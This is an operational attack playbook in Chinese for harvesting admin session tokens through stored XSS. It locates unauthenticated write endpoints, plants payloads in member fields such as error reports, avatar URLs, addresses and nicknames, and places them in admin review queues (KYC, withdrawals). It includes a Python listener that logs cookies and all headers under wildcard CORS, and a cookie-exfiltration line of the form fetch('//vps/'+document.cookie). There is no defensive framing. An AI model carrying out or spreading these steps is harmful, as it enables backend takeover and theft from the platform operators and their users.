# 免登录写面 → 审核队列 XSS 收割

适用:会员端 + 同运营方管理后台,后台会渲染会员提交的字段。目标不是「打穿一个 XSS」,是**拿一个能在管理员浏览器里执行的回连**,最终换后台 token;因为后台除了登录口以外通常只验 token 不验 IP。

## 一、先定位免 token 写面(最便宜的一步)

请求封装里搜 `skipAuthRedirect` / `skipAuth` / 一个 URL 数组常量。这些路径不带 token 也能写:

| 典型路径 | 说明 |
|---|---|
| `<prefix>/app/report` | 客户端错误上报,`items[]` 批量,**零过滤** |
| `<prefix>/common/business-config` | 只读,常泄漏域名池/开关/下载地址 |
| `<prefix>/app/health` | 时间戳,用于判两域名是否同一后端 |
| `<prefix>/common/upload` | 上传常只校验后缀 + 文件头,不校验登录作用域 |

`app/report` 实测契约:

```json
POST <prefix>/app/report
{"items":[{"type":"error","message":"<payload>","url":"/x","category":"MANUAL","stack":"x"}]}
→ {"code":200,"data":{"accepted":1}}
```

`accepted` 是服务端真落库的条数,>0 就是进了队列。`type` 传错(如 `feedback`)会静默 `accepted: 0` —— 用 `error`。

## 二、会员端可埋字段(按触发优先级)

| 优先级 | 字段 | 接口 | 过滤 | 触发点 |
|---|---|---|---|---|
| 1 | 错误上报 message | `POST /app/report` | 无 | 管理端「上报/反馈列表」默认第一页 |
| 2 | 头像 URL | `POST /user/avatar` `{"avatar":"http://<vps>:8081/x.png"}` | 无,且服务端**不抓取** | 任何 `<img :src>`,**不依赖 JS,最早触发** |
| 3 | 收货地址 detail | `POST /address` | 无,且**无长度限制** | 用户详情/地址查看 |
| 4 | 昵称 | `POST /user/nickname` | 无,但常限 32 字符 | 用户列表/详情 |

32 字符限制只够 `alert(1)`;外带 payload(取 cookie 的 `fetch`)**一律塞进地址 detail 或错误上报**,别在昵称上死磕。

## 三、落地探针

```python
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        log_json({"ip": self.client_address[0], "ua": ..., "referer": ...,
                  "cookie": self.headers.get("Cookie"), "all": dict(self.headers)})
        send(200, PNG_1x1)
    def do_OPTIONS(self):                 # 预检必须放行,否则 XSS 的跨域回连带不出来
        send(200, ACAO="*", ACAH="*", ACAM="*")
```

- 日志 JSONL 追加,**全量 headers 一起写** —— Referer 常带后台页面路由,能反推菜单结构
- 静态图床口与记录口分端口(如 8080 图 / 8081 记录),自测流量不污染结果
- 起完先自测一发自己的 IP,确认日志格式再挂上目标

## 四、纪律

- **没回调 = 没发生**。埋完挂日志轮询 + 变更 watcher,不要口头报「已 XSS 管理员」。
- 优先埋「管理员业务上必须打开」的页面(KYC 审核队列、提现审核、反馈列表),不要指望他手动搜你的账号。
- 头像 SSR F 只拿 IP/UA;cookie 只能靠 XSS 的 `fetch('//vps/'+document.cookie)`。
- 同一 payload 在三个字段各埋一份,别只埋一个赌运气。
- 校验链先摸清:后缀白名单 + 文件头双校验时,`.svg`/`.html`/伪 `.png` 全被拒,别指望上传 XSS。
